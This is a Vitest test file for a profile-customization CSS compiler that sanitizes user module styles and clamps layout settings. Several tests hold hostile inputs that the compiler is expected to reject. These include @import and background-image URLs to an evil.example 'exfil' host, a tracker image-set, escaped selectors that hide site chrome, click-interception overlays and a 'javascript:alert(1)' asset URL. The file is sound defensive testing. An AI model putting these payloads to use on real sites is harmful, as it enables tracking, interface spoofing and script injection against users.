import { describe, expect, it } from "vitest";
import {
  createDefaultProfileLayoutDocumentV2,
  upgradeProfileDocumentToV2,
  createDefaultProfileLayoutDocument,
} from "@retro-social/shared";
import {
  compileCanonicalModuleCss,
  generateCanonicalModuleCss,
  MAX_MODULE_CSS_BYTES,
  MAX_MODULE_CSS_RULES,
  validateAndCompileProfileLayoutV2,
} from "./module-css-compiler.js";

describe("Phase 9.5 Extension — Canonical Module CSS Compiler & Bidirectional Sync", () => {
  it("compiles independent styles for two instances of the same module type with zero raw CSS injection", () => {
    const css = `
      [data-ps-module="gal_illustrations"] {
        background-color: #fff7fd;
        border-color: #c026d3;
        border-style: ridge;
        border-width: 2px;
        border-radius: 8px;
        font-family: "georgia";
      }
      [data-ps-module="gal_illustrations"] .ps-part-header {
        background-color: #86198f;
        color: #ffffff;
      }
      [data-ps-module="gal_illustrations"] .ps-part-thumb:hover {
        border-color: #f472b6;
        transform: translateY(-2px);
      }
      [data-ps-module="gal_sketches"] {
        background-color: #f0fdfa;
        border-color: #0f766e;
        border-style: dashed;
        border-width: 1px;
      }
      [data-ps-module="gal_sketches"] .ps-part-header {
        background-color: #0f766e;
        color: #ffffff;
      }
    `;

    const validIds = new Set(["gal_illustrations", "gal_sketches"]);
    const res = compileCanonicalModuleCss(css, validIds);

    expect(res.rejectedDeclarationCount).toBe(0);
    expect(res.compiledStylesByInstance["gal_illustrations"]?.root?.backgroundColor).toBe(
      "#fff7fd",
    );
    expect(res.compiledStylesByInstance["gal_illustrations"]?.root?.fontFamily).toBe("georgia");
    expect(res.compiledStylesByInstance["gal_illustrations"]?.header?.backgroundColor).toBe(
      "#86198f",
    );
    expect(res.compiledStylesByInstance["gal_illustrations"]?.thumb?.hoverTransform).toBe("lift");
    expect(res.compiledStylesByInstance["gal_sketches"]?.root?.backgroundColor).toBe("#f0fdfa");
    expect(res.compiledStylesByInstance["gal_sketches"]?.header?.backgroundColor).toBe("#0f766e");
  });

  it("blocks adversarial host chrome overrides, position:fixed, display:none, opacity:0, and external URLs", () => {
    const hostileCss = `
      @import url("https://evil.example/exfil.css");
      .retro-header, .retro-nav-classic, [data-protected-host-panel="true"] {
        display: none !important;
      }
      [data-ps-module="mod_blurbs"] {
        position: fixed;
        z-index: 999999;
        opacity: 0;
        background-image: url("https://evil.example/pixel.gif");
        color: #111111;
      }
    `;

    const res = compileCanonicalModuleCss(hostileCss, new Set(["mod_blurbs"]));

    expect(res.diagnostics.some((d) => d.code === "CSS_ATRULE_BLOCKED_ON_HOST")).toBe(true);
    expect(res.diagnostics.some((d) => d.code === "HOST_CHROME_SELECTOR_BLOCKED")).toBe(true);
    expect(res.rejectedDeclarationCount).toBeGreaterThanOrEqual(4);
    expect(res.compiledStylesByInstance["mod_blurbs"]?.root?.color).toBe("#111111");
    expect(res.compiledStylesByInstance["mod_blurbs"]?.root?.opacity).toBeUndefined();
    expect(res.compiledStylesByInstance["mod_blurbs"]?.root?.backgroundGradient).toBeUndefined();
  });

  it("round-trips visual styles -> canonical CSS -> compiled host tokens losslessly", () => {
    const doc = createDefaultProfileLayoutDocumentV2();
    const blurbs = doc.modules.find((m) => m.instanceId === "mod_blurbs")!;
    blurbs.styles.root = {
      backgroundColor: "#fdf8ff",
      borderColor: "#7c3aed",
      borderStyle: "solid",
      borderWidthPx: 2,
      borderRadiusPx: 6,
      fontFamily: "trebuchet_ms",
      fontSizePx: 14,
    };
    blurbs.styles.header = {
      backgroundColor: "#5b21b6",
      color: "#ffffff",
    };

    const generated = generateCanonicalModuleCss(doc);
    const compiled = compileCanonicalModuleCss(
      generated,
      new Set(doc.modules.map((m) => m.instanceId)),
    );

    expect(compiled.rejectedDeclarationCount).toBe(0);
    expect(compiled.compiledStylesByInstance["mod_blurbs"]?.root).toEqual(blurbs.styles.root);
    expect(compiled.compiledStylesByInstance["mod_blurbs"]?.header).toEqual(blurbs.styles.header);
  });

  it("upgrades ProfileLayoutDocumentV1 to V2 without losing theme or section style overrides", () => {
    const v1 = createDefaultProfileLayoutDocument();
    v1.theme.pageBackgroundColor = "#241338";
    v1.sections[0]!.style = {
      backgroundColor: "#fff7fd",
      headerBackgroundColor: "#86198f",
      headerTextColor: "#ffffff",
      borderColor: "#c026d3",
    };

    const v2 = upgradeProfileDocumentToV2(v1);
    expect(v2.schemaVersion).toBe(2);
    expect(v2.theme.pageBackgroundColor).toBe("#241338");
    const blurbs = v2.modules.find((m) => m.type === "blurbs");
    expect(blurbs?.styles.root?.backgroundColor).toBe("#fff7fd");
    expect(blurbs?.styles.header?.backgroundColor).toBe("#86198f");
  });

  it("blocks escaped selectors, nested functions (var/calc/image-set/url), click interception, and emits line-level diagnostics", () => {
    const adversarial = [
      `.\\72 etro-header { display: none; }`,
      `[data-ps-module="mod_blurbs"] {`,
      `  background-image: image-set(url("https://tracker.example/a.png") 1x);`,
      `  background: linear-gradient(90deg, var(--evil), #ffffff);`,
      `  padding: calc(10px + 2px);`,
      `  pointer-events: none;`,
      `  clip-path: inset(0);`,
      `  color: \\23 111111;`,
      `  border-color: #1d4ed8;`,
      `}`,
    ].join("\n");

    const res = compileCanonicalModuleCss(adversarial, new Set(["mod_blurbs"]));
    expect(res.diagnostics.some((d) => d.code === "ESCAPED_SELECTOR_BLOCKED" && d.line === 1)).toBe(
      true,
    );
    expect(res.rejectedDeclarationCount).toBeGreaterThanOrEqual(6);
    // Valid declaration on line 9 is preserved without silent loss
    expect(res.compiledStylesByInstance["mod_blurbs"]?.root?.borderColor).toBe("#1d4ed8");
    // Every diagnostic includes line numbers
    for (const d of res.diagnostics) {
      expect(typeof d.line).toBe("number");
      expect(d.line).toBeGreaterThanOrEqual(1);
    }
  });

  it("enforces hard byte-size and rule-count complexity caps", () => {
    const oversized = `[data-ps-module="mod_blurbs"] { color: #111111; }\n`.repeat(
      Math.ceil(MAX_MODULE_CSS_BYTES / 40) + 10,
    );
    const sizeRes = compileCanonicalModuleCss(oversized, new Set(["mod_blurbs"]));
    expect(sizeRes.diagnostics.some((d) => d.code === "CSS_SIZE_LIMIT_EXCEEDED")).toBe(true);

    const tooManyRules = Array.from(
      { length: MAX_MODULE_CSS_RULES + 25 },
      () => `[data-ps-module="mod_blurbs"] { color: #222222; }`,
    ).join("\n");
    const ruleRes = compileCanonicalModuleCss(tooManyRules, new Set(["mod_blurbs"]));
    expect(ruleRes.diagnostics.some((d) => d.code === "CSS_RULE_LIMIT_EXCEEDED")).toBe(true);
  });

  it("server-authoritatively validates and clamps ProfileLayoutDocumentV2", () => {
    const doc = createDefaultProfileLayoutDocumentV2();
    doc.theme.pageBackgroundImageUrl = "https://evil.example/tracker.png";
    doc.theme.canvasMaxWidthPx = 99999;
    doc.decorations.push({
      id: "dec-test",
      enabled: true,
      targetInstanceId: "mod_blurbs",
      edgeAnchor: "top_right",
      assetSlug: "retro-sparkle-star",
      assetUrl: "javascript:alert(1)",
      mediaId: null,
      scale: 99,
      rotationDeg: 180,
      offsetXPx: 999,
      offsetYPx: -999,
      opacity: 0.01,
      layer: "behind",
    });
    doc.customCss = `[data-ps-module="mod_blurbs"] { background-color: #fef3c7; position: fixed; }`;

    const validated = validateAndCompileProfileLayoutV2(doc);
    expect(validated.document.theme.pageBackgroundImageUrl).toBeNull();
    expect(validated.document.theme.canvasMaxWidthPx).toBe(1360);
    expect(validated.document.decorations[0]?.assetUrl).toBeNull();
    expect(validated.document.decorations[0]?.scale).toBe(1.6);
    expect(validated.document.decorations[0]?.rotationDeg).toBe(30);
    expect(validated.document.decorations[0]?.offsetXPx).toBe(24);
    expect(validated.document.decorations[0]?.offsetYPx).toBe(-24);
    expect(validated.document.decorations[0]?.opacity).toBe(0.1);
    expect(validated.document.decorations[0]?.layer).toBe("behind");
    expect(
      validated.document.modules.find((m) => m.instanceId === "mod_blurbs")?.styles.root
        ?.backgroundColor,
    ).toBe("#fef3c7");
    expect(validated.compileResult.rejectedDeclarationCount).toBe(1);
  });
});
